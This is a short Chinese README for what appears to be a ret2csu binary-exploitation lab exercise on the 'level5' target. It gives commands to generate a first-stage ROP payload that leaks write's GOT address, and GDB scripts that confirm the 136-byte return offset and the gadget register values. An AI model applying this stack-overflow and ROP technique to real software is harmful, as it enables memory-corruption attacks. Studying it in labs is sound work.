# ret2csu GDB 验证脚本

在 `cases/ret2csu` 目录下运行，并先按 `analysis.md` 获取
`target/level5`、激活项目虚拟环境。

## 1. 生成输入

```bash
python debug/make_inputs.py
```

生成 `/tmp/ret2csu_in.txt` 和 `/tmp/ret2csu_payload1.bin`
（第一阶段 `write(1, write_got, 8)` 的完整 csu 链）。

## 2. 查看偏移

```bash
gdb -q ./target/level5 -batch -x debug/check_stack.gdb
```

应输出 `buf-to-ret = 0x88 (136)`。

## 3. 查看 csu 调用参数

```bash
gdb -q ./target/level5 -batch -x debug/check_csu.gdb
```

条件断点只停在 `r12=write_got=0x601018` 的那次调用（跳过启动时
`__libc_csu_init` 的初始化调用），应看到：

```text
rbx=0x0 rbp=0x1
r12=0x601018 r13=0x8 r14=0x601018 r15=0x1
rdi=0x1 rsi=0x601018 rdx=0x8
call target value = <libc write 的运行时地址>
```

即 `write(1, write_got, 8)` 的参数和调用目标都已就绪。
